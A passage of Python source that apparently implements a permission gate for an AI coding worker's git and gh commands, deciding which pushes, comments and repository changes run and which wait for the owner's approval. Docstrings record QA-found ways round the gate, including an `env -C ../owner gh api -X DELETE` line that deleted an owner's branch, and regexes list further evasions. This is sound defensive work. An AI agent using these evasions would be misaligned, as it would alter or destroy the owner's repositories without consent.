    when gh api's answer says it. None for a line that posts none so."""
    if "comment" not in command:
        return None
    for group in ("pr", "issue"):
        if found := plain_create(command, (group, "comment")):
            return said_comment(*found)
    if found := plain_create(command, ("api",)):
        return api_comment(*found)
    return None


def said_comment(words: list[str], settings: dict[str, str]) -> dict[str, str] | None:
    """`gh pr|issue comment`'s record (comment_post_target): one that posts a comment, its words
    read for certain (not an edit or a deletion of the account's last, nor the browser's)."""
    flags = gh_flags(words, COMMENT_FLAGS)
    unposted = ("--edit-last", "--delete-last", "--create-if-none", "--web", "--editor", "--help")
    if not flags.certain or any(flags.on(name) for name in unposted):
        return None
    valued = [name for name, (_, takes) in COMMENT_FLAGS.items() if takes]
    valued += [f"-{COMMENT_FLAGS[name][0]}" for name in valued]
    named = option_free(words, valued)
    if len(named) > 1:
        return None
    repo = (flags.values.get("--repo") or [settings.get("GH_REPO", "")])[-1]
    number = named[0] if named else ""
    if found := CREATED_PR_URL.fullmatch(number) or ISSUE_URL_NAMED.fullmatch(number):
        repo, number = f"{found[1]}/{found[2]}", found[3]
    else:  # (A number, `#12`; else a branch's PR, or the current one.)
        number = str(int(number.lstrip("#"))) if number.lstrip("#").isdigit() else ""
    return {"anchor": "issuecomment-", "repo": github_name(repo) if repo else "",
            "number": number, "api": ""}  # fmt: skip


def api_comment(words: list[str], settings: dict[str, str]) -> dict[str, str] | None:
    """gh api's POST of a comment's record (comment_post_target): its answer printed as GitHub
    gave it (COMMENT_API_OPTIONS only)."""
    at = 0
    while at < len(words):
        word = words[at]
        at += 1
        if word == "--":
            break
        if not word.startswith("-") or len(word) == 1:
            continue
        name, equals, _ = word.partition("=") if word.startswith("--") else (word[:2], word[2:], "")
        if name not in COMMENT_API_OPTIONS:
            return None
        at += 0 if equals else 1
    method, endpoint, fields, _, inputs, host = gh_api_options(words)
    if host or (method or "POST").upper() != "POST" or not (method or fields or inputs):
        return None
    url = API_URL_HOST.match(endpoint)
    if UNSETTLED.search(endpoint) or (url and url[1].lower() not in GITHUB_API_HOSTS):
        return None
    path = api_path(endpoint)
    for pattern, anchor in COMMENT_POST_PATHS:
        if found := pattern.fullmatch(path):
            placeholder = found[1] in {"{owner}", ":owner"} or found[2] in {"{repo}", ":repo"}
            repo = "" if placeholder else github_name(f"{found[1]}/{found[2]}")
            return {"anchor": anchor, "repo": repo, "number": found[3], "api": "1"}
    return None


def printed_comments(output: str, target: dict[str, str]) -> list[str]:
    """The keys of the comment a line's post printed (OWN_COMMENTS: "owner/repo#issuecomment-N",
    "#discussion_rN", "#commitcomment-N"; "node:<id>" by gh api's answer): `gh pr|issue
    comment`'s URL, gh api's answer (its id, its node and its URL), the one such in all the line
    printed and the last of it (what ran before gh printed first), of the comment `target` says
    (comment_post_target); none for another."""
    text = TERMINAL_CODES.sub("", output or "")
    lines = [line.strip() for line in text.splitlines()]
    while lines and (not lines[-1] or AGENT_MARKS.fullmatch(lines[-1])):
        lines.pop()
    if not target.get("api"):
        urls = {line for line in lines if COMMENT_POSTED_URL.fullmatch(line)}
        if len(urls) != 1 or not lines or lines[-1] not in urls:
            return []
        return comment_keys(lines[-1], target, None)
    decoder, found, at = json.JSONDecoder(), [], 0
    while (start := text.find("{", at)) != -1:
        if start and text[start - 1] != "\n":
            at = start + 1
            continue
        try:
            answer, at = decoder.raw_decode(text, start)
        except ValueError:
            at = start + 1
            continue
        found.append((answer, at))
    if len(found) != 1 or not isinstance(answer := found[0][0], dict):
        return []
    after = (line.strip() for line in text[found[0][1] :].splitlines())
    if any(line and not AGENT_MARKS.fullmatch(line) for line in after):
        return []
    url, number, node = answer.get("html_url"), answer.get("id"), answer.get("node_id")
    if not isinstance(url, str) or type(number) is not int:
        return []
    keys = comment_keys(url, target, number)
    if keys and isinstance(node, str) and COMMENT_NODE.fullmatch(node):
        keys.append(f"node:{node}")
    return keys


def comment_keys(url: str, target: dict[str, str], number: int | None) -> list[str]:
    """A posted comment's key by its URL (printed_comments), when it is the comment `target`
    says: its kind, its repository and its PR's or issue's number where the line named them, its
    id gh api's answer's where it gave one."""
    found = COMMENT_POSTED_URL.fullmatch(url.strip())
    if not found or found[4] != target["anchor"]:
        return []
    repo = f"{found[1]}/{found[2]}".lower()
    if target["repo"] and repo != target["repo"]:
        return []
    if target["number"] and found[3] != target["number"]:
        return []
    if number is not None and int(found[5]) != number:
        return []
    return [f"{repo}#{found[4]}{int(found[5])}"]


def repo_create_target(command: str) -> tuple[str, str, bool] | None:
    """What a line's `gh repo create` names, as its record takes one (plain_create): its owner
    ("" when it names none: the account's), its name (lowercase), and whether it makes it
    private; None for a line that runs no such create, or names its repository unplainly. Read
    as the line starts, of all of it (as pr_create_target)."""
    found = plain_create(command, ("repo", "create"))
    named = option_free(found[0], REPO_CREATE_VALUED) if found else []
    if not found or len(named) != 1 or UNSETTLED.search(named[0]):
        return None
    if isinstance(named[0], Splitting):
        return None
    parts = named[0].lower().split("/")
    if len(parts) == 3 and parts[0] in GITHUB_HOSTS:
        parts = parts[1:]
    if len(parts) > 2 or not all(parts):
        return None
    owner, name = (parts[0], parts[1]) if len(parts) == 2 else ("", parts[0])
    return owner, name, bool(flag_on(found[0], {"--private"}))


def printed_repo(output: str, owner: str, name: str) -> str | None:
    """The repository a create made ("owner/repo", lowercase), by what its line printed: the one
    repository in all of it (gh's URL for it, its "Created repository"), as the create names it
    (`owner` "": its owner as gh printed it)."""
    printed = {
        f"{said[1] or said[3]}/{(said[2] or said[4]).removesuffix('.git')}".lower()
        for line in printed_lines(output)
        if (said := CREATED_REPO_LINE.fullmatch(line))
    }
    if len(printed) != 1:
        return None
    repo = printed.pop()
    if repo.partition("/")[2] != name or (owner and repo.partition("/")[0] != owner):
        return None
    return repo


def created_repo(command: str, output: str) -> tuple[str | None, bool]:
    """The repository a line's `gh repo create` made, by its record (repo_create_target,
    printed_repo), and whether the create made it private."""
    target = repo_create_target(command)
    repo = printed_repo(output, target[0], target[1]) if target else None
    return repo, bool(repo and target and target[2])


def push_repo(push: Push, added: dict[str, tuple[str, str]]) -> str:
    """The GitHub repository a push goes to ("owner/repo", lowercase), as its words and its
    folder's configuration say (a remote the same line adds counts: `added`); "" when that can't
    be told (one of several, a URL git may rewrite otherwise, another repository's folder)."""
    if push.remote is None or push.redirected or push.alias or push.anonymous:
        return ""
    if UNSETTLED.search(push.remote) or UNSETTLED.search(push.folder or "$"):
        return ""
    seen = remotes_of(push.folder)
    gitdir = Path(push.folder or ".") / ".git"
    fresh = gitdir.is_absolute() and not (gitdir.is_symlink() or gitdir.exists())
    if fresh and FRESH_MAYBE in added:
        around = git_output(["-C", str(gitdir.parent), "rev-parse", "--git-dir"], 4096)
        if around is None or around[0] == 0:
            return ""  # (In another repository, the init may fail: which one, not told.)
    if fresh and (FRESH in added or FRESH_MAYBE in added):
        seen = remotes_of(os.sep)  # (A new repository there: git's own settings, no remote.)
    if seen is None or "*" in added:
        return ""
    names = {push.remote} if push.remote else seen.bare()
    repos = set()
    for name in names or {""}:
        how, url = added.get(name, ("", ""))
        if how == "?" or (how == "url" and len(seen.urls.get(name, [])) > 1):
            return ""  # (Changed in a way not read here; one of several, which git won't set.)
        if how == "pushurl":
            urls = [rewritten(url, seen.insteadof)] if url else []
        elif (how == "url" and name not in seen.pushurls) or (
            how == "add" and name not in seen.urls
        ):
            urls = [rewritten(url, seen.pushinsteadof or seen.insteadof)] if url else []
        else:  # (A push URL goes before a URL; an add where one is already: git refuses it.)
            urls = seen.push_urls(name)
        repos |= {remote_repo(url) for url in urls} or {""}
    return repos.pop() if len(repos) == 1 else ""


def pushes_home(push: Push, added: dict[str, tuple[str, str]]) -> bool:
    """Whether a push goes where the worker's own branches are: a remote the line leaves as its
    folder's configuration has it (as before), or one the line points elsewhere, or a URL, whose
    repository is one its folder's remotes point to, or one its tasks created (0.1.73 RC5-3: a
    force push of its own branch, routed to another repository, is not its own)."""
    remote = push.remote or ""
    if "*" not in added and remote not in added and "/" not in remote and ":" not in remote:
        return True
    target = push_repo(push, added)
    if not target:
        return False
    seen = remotes_of(push.folder)
    home = {
        remote_repo(url)
        for urls in [
            *(seen.urls.values() if seen else ()),
            *(seen.pushurls.values() if seen else ()),
        ]
        for url in urls
    }
    return target in home or repo_is_own(target)


# What may point gh's git at another repository, or its configuration, set for gh or for what
# runs after it (gh_env_repointed): as for a push (GIT_ELSEWHERE_NAMES), but only what changes
# which repository or configuration git reads (`GIT_PAGER=cat gh …` changes none), and not PATH:
# another git there is one the worker wrote, a script's, which the floor doesn't read. Appended to
# too (`HOME+=/x`: QA's RC3 report), which the shell's reader takes for no assignment (APPENDS).
GH_ELSEWHERE_NAMES = re.compile(
    r"(?:HOME|XDG_CONFIG_HOME|GIT_(?:DIR|WORK_TREE|COMMON_DIR|CONFIG\w*|CEILING_DIRECTORIES"
    r"|DISCOVERY_ACROSS_FILESYSTEM))\+?="
)
APPENDS = re.compile(r"[A-Za-z_][A-Za-z0-9_]*\+=")
GH_ELSEWHERE_NAME = re.compile(GH_ELSEWHERE_NAMES.pattern.removesuffix("="))
# gh's own pick of a repository among the remotes (`gh repo set-default` but as default_set reads
# it, and the key it writes), and a file of configuration git includes, which may hold remotes:
# in what a line runs (gh_view).
GH_RESOLVES = re.compile(
    r"gh-resolved|\brepo\s+set-default\b|\binclude\.path\b|\bincludeif\.", re.IGNORECASE
)
# What may run a line's gh after a command written after it (gh_later): a job in the background
# (`&`, not `&&` or `|&`), a coprocess, a trap, a program setsid starts and leaves; a loop's next
# turn, a function called later.
GH_BACKGROUND = re.compile(r"(?<![&|])&(?!&)")
GH_LATER = frozenset({"coproc", "trap", "setsid"})
GH_LATER_WORDS = frozenset({"for", "while", "until", "select", "function"})
# `git remote`'s commands that change no remote's URL (gh_reads_only): none (`-v`), the URLs
# shown, remote-tracking branches pruned or updated, or their HEAD set; and `gh repo
# set-default`'s options that only show its choice.
GIT_REMOTE_READS = frozenset({"", "get-url", "show", "prune", "set-head", "update"})
GH_DEFAULT_SHOWN = frozenset({"-v", "--view", "-h", "--help"})
# What of a line may change gh's remotes (gh_view): git's commands that change a remote or git's
# configuration, and `init`; gh's that make a repository a remote or choose one; programs that
# run git with words of their own (a path found, their input's).
GIT_REPOINTS = frozenset({"remote", "config", "init"})
GH_REPOINTS = frozenset({("repo", "create"), ("repo", "new"), ("repo", "set-default")})
GIT_FEEDERS = frozenset({"find", "parallel"})
# The line whose gh's repository the floor reads, and its folder (floor_shell; here_repo).
GH_LINE: contextvars.ContextVar[tuple[str, str] | None] = contextvars.ContextVar(
    "GH_LINE", default=None
)
# A repository a `gh repo set-default` names where a step after it may run though it failed (`;`):
# gh works on that one or on the folder's (gh_set_default), and the floor reads the line's gh with
# each (GH_PICK_FOLDER: the folder's; floor_shell, gh_candidates).
EITHER = "?"
GH_PICK_FOLDER: contextvars.ContextVar[bool] = contextvars.ContextVar(
    "GH_PICK_FOLDER", default=False
)


@functools.lru_cache(maxsize=16)
def gh_repoint(command: str, cwd: str = "") -> str | None:
    """How a line may change the repository gh resolves from its folder's remotes (QA's R2-2 on
    0.1.77 RC2: real gh 2.89.0 then deleted the owner's branch, made a release in their public
    repository, edited their PR): None where it doesn't; "" where it may, which isn't known
    then; the repository `gh repo set-default` names (gh_set_default). Read in what runs up to
    its last gh (but a set-default), and on it; in all of a line that may run a gh after a
    command written after it (gh_later). A remote added, set, renamed or removed, or a URL
    rewritten (line_remotes, of gh_view: what only reads them, and a push URL alone, move no
    gh); gh's choice otherwise, or a file included (GH_RESOLVES); a file of git's configuration
    written (`>> .git/config`, `~/.gitconfig`: config_written); GIT_DIR, GIT_WORK_TREE,
    GIT_CONFIG_…, HOME or XDG_CONFIG_HOME set for gh or for what runs after it
    (gh_env_repointed); a .git replaced or the checkout swapped (F2: git_replaced). "" where
    the line can't be split so."""
    parts = line_parts(command)
    if parts is None:
        return ""
    sets = [default_set(text) for text, _ in parts]
    ghs = [at for at, (text, _) in enumerate(parts) if sets[at] is None
           and (GH_WORD.search(text) or GH_WORD.search(squashed(text)))]  # fmt: skip
    if not ghs:
        return None
    later = gh_later(command)
    end = len(parts) if later else ghs[-1] + 1
    text = command if end == len(parts) else joined_parts(parts[:end])  # (Read once: kept.)
    kept = [part for at, part in enumerate(parts[:end]) if sets[at] in (None, "")]
    try:
        commands = line_commands(text)
        shown = commands if len(kept) == end else line_commands(joined_parts(kept))
    except TooComplexError:
        return ""
    if git_replaced(text, cwd) or config_written(text, cwd) or gh_env_repointed(commands):
        return ""
    named = gh_set_default(parts[:end], sets[:end], later)
    view = gh_view(shown)
    if named == "" or view is None or GH_RESOLVES.search(view):
        return ""
    if any(how != "pushurl" for how, _ in line_remotes(view, cwd).values()):
        return ""
    return named


def joined_parts(parts: Sequence[tuple[str, str]]) -> str:
    """A line's top-level commands (line_parts) written again, each joined to the next as it was."""
    return " ".join(
        text if at == len(parts) - 1 else f"{text} {joiner}"
        for at, (text, joiner) in enumerate(parts)
    )


def gh_later(command: str) -> bool:
    """Whether a line may run a gh after a command written after it, so that what changes gh's
    repository is read in all of it (gh_repoint; QA's re-check of e3658b2a: `(sleep 1; gh …) &
    git remote set-url …`, `coproc gh …;`, `trap 'gh …' EXIT;`): a job in the background, a
    process substitution (`<(…)`, `>(…)`: QA's RC3 report), a coprocess, a trap, setsid
    (GH_LATER), a loop, a function (GH_LATER_WORDS, `f() {`). True where it can't be read so."""
    parsed = shell_commands(command, True)
    if parsed is None or any(DEFINES_FUNCTION.search(t) for t in (command, squashed(command))):
        return True
    commands = parsed[0]
    for at, (joiner, words) in enumerate(commands):
        if GH_BACKGROUND.search(joiner) or (words and words[0] in GH_LATER_WORDS):
            return True
        bare = bool(words) and isinstance(words[-1], Redirecting) and words[-1] in {"<", ">"}
        if bare and at + 1 < len(commands) and commands[at + 1][0].startswith("("):
            return True  # (A process substitution, `<(…)`, `>(…)`: it runs beside the line.)
        rest = unwrapped(words)[0]
        if rest and program_of(rest[0]) in GH_LATER:
            return True
    return False


def default_set(text: str) -> str | None:
    """What a part of a line (line_parts) that is a plain `gh repo set-default` does: "-" where
    it only shows gh's choice (`--view`), the repository it names ("owner/repo", on github.com),
    "" otherwise (`--unset`, another host's); None where it is not one (another command; one
    with variables set for it, a wrapper, a substitution: read as any other, GH_RESOLVES)."""
    if "set-default" not in text:
        return None
    parsed = shell_commands(text)
    if parsed is None or parsed[1] or len(parsed[0]) != 1:
        return None
    words = parsed[0][0][1]
    if not words or program_of(words[0]) != "gh":
        return None
    path, after = gh_path(list(words[1:]))
    if path[:2] != ["repo", "set-default"]:
        return None
    if GH_DEFAULT_SHOWN & set(after):
        return "-"
    if len(after) != 1 or not (after[0].count("/") == 1 or "github.com/" in after[0].lower()):
        return ""
    return github_name(after[0])


def gh_set_default(
    parts: Sequence[tuple[str, str]], sets: Sequence[str | None], later: bool
) -> str | None:
    """The repository a line's gh works on after its `gh repo set-default <repo>` (default_set:
    `sets`, of its `parts`), as gh then takes it: None where it has none; that repository where
    each names it, no gh runs before the first (on the folder's), and each step after it runs
    only where it did, in its folder (joined by `&&`, none that may move the shell: a `cd`,
    `source`, `eval`); where a step after it may run though it failed (`;`, a new line: QA's G-3
    on 0.1.77 RC3), that repository or the folder's (EITHER: floor_shell reads gh for each); ""
    otherwise (in a line that may run its gh later, too: gh_later)."""
    named = {given for given in sets if given not in (None, "-")}
    if not named:
        return None
    if later or len(named) != 1 or "" in named:
        return ""
    first = next(at for at, given in enumerate(sets) if given in named)
    if any(sets[at] is None and (GH_WORD.search(text) or GH_WORD.search(squashed(text)))
           for at, (text, _) in enumerate(parts[:first])):  # fmt: skip
        return ""
    joiners = {joiner for _, joiner in parts[first:-1]}
    if not joiners <= {"&&", ";", "\n"}:
        return ""
    for text, _ in parts[first + 1 :]:
        parsed = shell_commands(text)
        if parsed is None or CD_NAMED.search(squashed(text)):
            return ""
        for _, words in parsed[0]:
            rest = unwrapped(words)[0]
            if rest and program_of(rest[0]) in SHELL_READS:
                return ""
    return named.pop() if joiners <= {"&&"} else EITHER + named.pop()


def gh_view(commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]]) -> str | None:
    """What of a line may change gh's remotes, for line_remotes to read (gh_repoint), one command
    a line, of each simple command it runs (`commands`: line_commands, its substitutions' and
    scripts' too): git's that change a remote or git's configuration (GIT_REPOINTS; not what
    only reads them: gh_reads_only), without the variables set and wrappers before it and its
    options that point it at another repository (`HOME=… git remote …`, `git --git-dir=… config
    …`: read as the folder's own; theirs alone otherwise); gh's that make a remote or choose one
    (GH_REPOINTS); git run by xargs, find or parallel (GIT_FEEDERS: words not all read here).
    What else a line runs changes no remote, but as git_replaced (a .git replaced, the checkout
    swapped), config_written and gh_env_repointed read it: a build copied, a message that names
    a key. None where a `git init` that isn't plain may put the folder's .git elsewhere
    (`--separate-git-dir`: init_plain)."""
    kept: list[str] = []
    for words, rest in commands:
        program = program_of(rest[0]) if rest else ""
        if program == "git":
            sub, _, own = git_command_given(rest)
            if sub == "init" and not init_plain(own):
                return None
            if unwrapped(list(words))[1]:
                kept.append(shlex.join(words))  # (xargs: its input's words too.)
            elif sub in GIT_REPOINTS and not gh_reads_only(program, rest):
                kept.append(shlex.join(git_here(rest)))
        elif program == "gh":
            if tuple(gh_path(list(rest[1:]))[0][:2]) in GH_REPOINTS and not gh_reads_only(
                program, rest
            ):
                kept.append(shlex.join(words))
        elif program in GIT_FEEDERS and any(program_of(word) == "git" for word in rest[1:]):
            kept.append(shlex.join(rest))
    return "\n".join(kept)


def git_here(rest: Sequence[str]) -> tuple[str, ...]:
    """git's words without its options that point it at another repository (`--git-dir`,
    `--work-tree`): what it changes read as the folder's own (gh_view)."""
    kept, at = [rest[0]], 1
    while at < len(rest) and rest[at].startswith("-"):
        size = 2 if rest[at] in GIT_GLOBAL_VALUED else 1
        if rest[at].partition("=")[0] not in {"--git-dir", "--work-tree"}:
            kept += rest[at : at + size]
        at += size
    return (*kept, *rest[at:])


def gh_reads_only(program: str, rest: Sequence[str]) -> bool:
    """Whether a command (its program, its words past env, nice…) only reads the remotes or git's
    configuration (gh_view): `git remote` but its commands that change a remote
    (GIT_REMOTE_READS), `git config` that reads (config_reads), `gh repo set-default --view`."""
    if program == "git":
        sub, _, own = git_command_given(rest)
        if sub == "remote":
            return next((word for word in own if word[:1] != "-"), "") in GIT_REMOTE_READS
        return sub == "config" and config_reads(list(own))
    if program == "gh":
        path, after = gh_path(list(rest[1:]))
        return path[:2] == ["repo", "set-default"] and bool(GH_DEFAULT_SHOWN & set(after))
    return False


def gh_env_repointed(commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]]) -> bool:
    """Whether what a line runs (`commands`: line_commands, its scripts' too, `eval`'s) may point
    gh's git at another repository or its configuration, as a push's do (repoints_before_push)
    but by GH_ELSEWHERE_NAMES alone: set for gh (`HOME=… gh`, `env GIT_DIR=… gh`, `nice env …`;
    for a command that runs gh, `sh -c 'gh …'`), set alone, for what runs after, or by a
    command that sets or reads variables (`export`, `eval 'export …'`, `read`: repoints). Set
    for another command (`HOME=… npm test`, `GIT_DIR=… git status`), they are its alone; git's
    own commands are read by gh_view and git_replaced."""
    for words, rest in commands:
        if rest and APPENDS.match(rest[0]):  # (`HOME+=/x`, alone or before a command.)
            set_first = itertools.takewhile(lambda w: APPENDS.match(w) or ASSIGNMENT.match(w), rest)
            if any(GH_ELSEWHERE_NAMES.match(word) for word in set_first):
                return True
        program = program_of(rest[0]) if rest else ""
        runs_gh = program in {"", "gh"} or (program != "git" and GH_WORD.search(" ".join(rest)))
        if runs_gh and any(GH_ELSEWHERE_NAMES.match(w) for w in words[: len(words) - len(rest)]):
            return True
        if program not in {"", "git", "gh"} and repoints(
            rest, GH_ELSEWHERE_NAMES, GH_ELSEWHERE_NAME
        ):
            return True
    return False


def gh_line_repointed() -> bool:
    """Whether the line whose gh's repository the floor reads may re-point it (gh_repoint)."""
    line = GH_LINE.get()
    return line is not None and gh_repoint(*line) == ""


def here_repo() -> str:
    """The GitHub repository gh works on in the line's folder (GH_HERE), as gh picks it: the one
    `gh repo set-default` chose, else upstream, github or origin, else its one remote; "" when
    not known. Where the line's own set-default may have failed (EITHER), the one it names, or
    the folder's (GH_PICK_FOLDER)."""
    if (named := GH_REPO_NAMED.get()) is not None:
        return named  # (GH_REPO's, as gh takes it over the folder's.)
    folder = GH_HERE.get()
    if not folder:
        return ""  # (Not known, nor what a set-default there named: `env -C …`, QA's G-1.)
    if (line := GH_LINE.get()) is not None and (chosen := gh_repoint(*line)) is not None:
        if not chosen.startswith(EITHER):
            return chosen  # (Re-pointed in the line, not known: QA's R2-2 on 0.1.77 RC2; or named.)
        if not GH_PICK_FOLDER.get():
            return chosen[1:]  # (As a set-default that worked named it; the folder's: G-3.)
    seen = remotes_of(folder)
    if seen is None:
        return ""
    for name in [*seen.resolved, "upstream", "github", "origin"]:
        if name in seen.urls:
            return remote_repo(seen.urls[name][0])
    return remote_repo(next(iter(seen.urls.values()))[0]) if len(seen.urls) == 1 else ""


def want(repo: str):
    """A repository whose facts on GitHub the floor would read this line by (Events asks)."""
    if repo and (wanted := WANTED.get()) is not None:
        wanted.add(repo)


def repo_is_own(repo: str) -> bool:
    """Whether a repository is the worker's own: one its tasks created (OWN_REPOS), or a new one
    whose only branches are its own (GitHub's word: FACTS, asked for when not known)."""
    if not repo:
        return False
    if repo in OWN_REPOS.get():
        return True
    facts = (FACTS.get() or {}).get(repo)
    if facts is None or facts.get("branches") is None:
        want(repo)
        return False
    return repo_new(facts, OWN_BRANCHES.get())


def gh_repo_own(repo: str) -> bool:
    """repo_is_own, for gh: on another host than github.com (GH_HOST), where Chief of Staff knows
    no repository, none is."""
    return not HOST_ELSEWHERE.get() and repo_is_own(repo)


def gh_repo_private(repo: str) -> bool | None:
    """repo_private, for gh: not known on another host than github.com (GH_HOST)."""
    return None if HOST_ELSEWHERE.get() else repo_private(repo)


def repo_new(facts: dict, own: Iterable[str]) -> bool:
    """Whether GitHub's word on a repository says it is new: none of its branches but the
    worker's own (`own`), none at all for an empty one."""
    branches = facts.get("branches")
    if not isinstance(branches, list) or int(facts.get("count", len(branches))) > len(branches):
        return False
    return set(branches) <= set(own)


def repo_private(repo: str) -> bool | None:
    """Whether a repository is private (GitHub's word, or the record of one its tasks created:
    FACTS); None when not known (asked for)."""
    facts = (FACTS.get() or {}).get(repo) if repo else None
    if facts is None or facts.get("private") is None:
        want(repo)
        return None
    return bool(facts["private"])


def default_push_refusal(command: str, cwd: str) -> str | None:
    """A push that may update the default branch (pushes_default) of a repository the worker's
    tasks created, or of a new one (repo_is_own), runs; any other waits for the owner's OK."""
    if not pushes_default(command, cwd):
        return None
    if LIFTED.get():
        return None
    found = judged(command, cwd)
    checked = checked_branches(found)
    added = line_remotes(command, cwd)
    repos = {push_repo(push, added) for push in found if default_hit(push, checked, command, cwd)}
    owned = [repo_is_own(repo) for repo in repos]  # (Each asked of: GitHub's word on all.)
    if repos and "" not in repos and all(owned):
        return None
    return gated(DEFAULT_PUSH)


def line_folder(command: str, cwd: str, unquoted: str | None = None) -> str:
    """The folder gh works in on a line (GH_HERE): its own, or, where the line may move (a `cd`,
    `pushd`, GH_REPO…: FLOOR_MOVES), the one its plain `cd`s take it to (gh_folder), "" when
    that is not known. A gh another command runs in a folder of its own (`env -C`) is read in
    none, that gh alone (gh_runs_in_own)."""
    unquoted = squashed(command) if unquoted is None else unquoted
    moves = any(word in unquoted for word in ("cd", "pushd", "popd", "GH_REPO"))
    return gh_folder(command, cwd) if moves and FLOOR_MOVES.search(unquoted) else cwd


# What runs the command after it in a folder of its own (folder_given): env's `-C DIR`, `--chdir`
# (env_options, as the push side reads it; GNU's on macOS is `genv`), sudo's `-D DIR`,
# `--chdir` (and its root: `-R`, `--chroot`), find's `-execdir` and `-okdir` (each found file's
# folder), parallel's `--wd`, and the folder option of a program that runs a command
# (`uv run --directory`, `pnpm -C`, `yarn --cwd`, fd's `--base-directory`: RUNNER_FOLDERS); and
# the words that may name one, in a line as squashed reads it (GH_MOVERS: none, none read).
GH_MOVERS = re.compile(
    r"\b(?:g?env|sudo|find|parallel|uvx?|poetry|pdm|pipx|hatch|rye|pnpm|pnpx|yarn|bunx?|npm|npx"
    r"|fd|fdfind)\b"
)
ENVS = frozenset({"env", "genv"})
SUDO_MOVES = frozenset("DR")
SUDO_LONG_MOVES = frozenset({"--chdir", "--chroot"})
SUDO_LONG_VALUED = frozenset({"--user", "--group", "--host", "--prompt", "--role", "--type",
                              "--close-from", "--command-timeout", "--other-user"})  # fmt: skip
FIND_MOVES = frozenset({"-execdir", "-okdir"})
PARALLEL_MOVES = frozenset({"--wd", "--workdir"})
FOLDER_RUNNERS = frozenset(set(COMMAND_RUNNERS) - {"find"}) | RUN_FIRST | {"fd", "fdfind"}
RUNNER_FOLDERS = CHECKOUT_FOLDER_OPTIONS | {"--base-directory"}


# Where nothing changes (gh_runs_in_own: a command that runs its gh where the line is); and
# whether the floor reads a gh another command runs in a folder of its own (folder_unknown).
UNMOVED = contextlib.nullcontext()
GH_MOVED: contextvars.ContextVar[bool] = contextvars.ContextVar("GH_MOVED", default=False)


def gh_runs_in_own(
    words: Sequence[str], rest: Sequence[str], movers: bool = True
) -> contextlib.AbstractContextManager[None]:
    """gh's folder (GH_HERE) while the floor reads a simple command (its words; `rest`, what it
    runs past env, nice…: unwrapped): not known where the command runs the gh it runs, or its
    scripts' (`sh -c`, find's `-execdir sh -c`), in a folder of its own, as after `pushd` (QA's
    G-1 on 0.1.77 RC3: `env -C ../owner gh api -X DELETE 'repos/{owner}/{repo}/…'` deleted the
    owner's branch): a mover before gh (folder_given), or anywhere in a command gh runs under
    (find, parallel, `uv run`). That gh's alone (QA's N-1 on RC4): `uv run --directory docs
    mkdocs gh-deploy` runs no gh, and the line's other gh run in its folder. `movers`: whether
    the line may name one at all (GH_MOVERS)."""
    gh_itself = bool(rest) and program_of(rest[0]) == "gh"
    if not movers or not folder_given(words[: len(words) - len(rest)] if gh_itself else words):
        return UNMOVED
    return folder_unknown()


@contextlib.contextmanager
def folder_unknown():
    """gh's folder (GH_HERE) not known, while the floor reads what runs in one of its own (and
    that it is so: GH_MOVED, as its card says)."""
    token, moved = GH_HERE.set(""), GH_MOVED.set(True)
    try:
        yield
    finally:
        GH_MOVED.reset(moved)
        GH_HERE.reset(token)


def folder_given(words: Sequence[str]) -> bool:
    """Whether a command's words give what they run a folder of its own (as GH_MOVERS says):
    env's or genv's `-C` (env_options), sudo's `-D` (sudo_moves), find's `-execdir`, parallel's
    `--wd`, a runner's folder option (`uv run --directory`, `pnpm -C`: RUNNER_FOLDERS)."""
    seen: set[str] = set()
    for at, word in enumerate(words):
        name = program_of(word)
        if name in ENVS:
            moved = env_options(words, at + 1)[0] is not None
        elif name == "sudo":
            moved = sudo_moves(words, at + 1)
        else:
            option = word.partition("=")[0]
            moved = (
                (word in FIND_MOVES and "find" in seen)
                or (option in PARALLEL_MOVES and "parallel" in seen)
                or (option in RUNNER_FOLDERS and not seen.isdisjoint(FOLDER_RUNNERS))
            )
        if moved:
            return True
        seen.add(name)
    return False


def sudo_moves(words: Sequence[str], at: int = 0) -> bool:
    """Whether sudo's options (its words from `at`) run its command in another folder or root:
    `-D DIR`, `-R DIR`, `--chdir`, `--chroot`, in a cluster too (`-nD DIR`)."""
    valued = FED_WRAPPERS["sudo"]
    while at < len(words):
        word, at = words[at], at + 1
        if word == "--" or word[:1] != "-" or word == "-":
            return False
        if word.startswith("--"):
            name, has, _ = word.partition("=")
            if name in SUDO_LONG_MOVES:
                return True
            at += name in SUDO_LONG_VALUED and not has
            continue
        for index, letter in enumerate(word[1:], 1):
            if letter in SUDO_MOVES:
                return True
            if letter in valued:
                at += index == len(word) - 1  # (Its value: the next word.)
                break
    return False


# What a `cd` takes but its folder (gh_folder), and what a folder it is given may not hold: a word
# the shell makes, a pattern, `-` (the last folder), `~user`; a step that may move the shell
# otherwise (`builtin cd`, `eval "cd x"`, zsh's `chdir`, a script it reads).
CD_OPTIONS = frozenset({"-P", "-L", "--"})
CD_UNREAD = re.compile(r"[\x00\x01\x02$`*?\[{]|^-|^~[^/]")
CD_NAMED = re.compile(r"(?<![\w-])(?:cd|chdir|pushd|popd)(?![\w-])")
SHELL_READS = frozenset({"source", ".", "eval", "exec"})


def gh_folder(command: str, cwd: str) -> str:
    """The folder a line's gh runs in after its `cd`s (Copilot's lane on 0.1.77 RC1: `cd newrepo
    && gh pr edit 1`, the task's own PR, got a card, its repository not read): from `cwd`,
    through each step that is a plain `cd` (its first word), in a line whose steps up to its
    last gh are joined by `&&` alone (a `cd` that fails stops the rest), the same folder for
    each gh. "" where it is not known: a `pushd`, `popd`, GH_REPO, CDPATH or HOME the line
    names, a step joined otherwise (`;`, `||`, a pipe) or grouped (a subshell), a `cd` to a
    word the shell makes or to `-`, or another step that names one or reads a script."""
    if not cwd or re.search(r"\b(?:pushd|popd|GH_REPO|CDPATH|HOME|OLDPWD)\b", command):
        return ""
    parsed = shell_commands(command)
    if parsed is None:
        return ""
    steps = [(joiner, [str(word) for word in words]) for joiner, words in parsed[0]]
    runs = [unwrapped(words)[0] if words else [] for _, words in steps]
    ghs = [at for at, rest in enumerate(runs) if rest and program_of(rest[0]) == "gh"]
    if not ghs or any(joiner != ("&&" if at else "") for at, (joiner, _) in enumerate(steps)
                      if at <= ghs[-1]):  # fmt: skip
        return ""
    folder, found = cwd, set()
    for (_, words), rest in zip(steps[: ghs[-1] + 1], runs, strict=False):
        name = program_of(rest[0]) if rest else ""
        if words[:1] == ["cd"]:
            given = [word for word in words[1:] if word not in CD_OPTIONS]
            if len(given) > 1 or (given and (not given[0] or CD_UNREAD.search(given[0]))):
                return ""
            target = given[0] if given else "~"
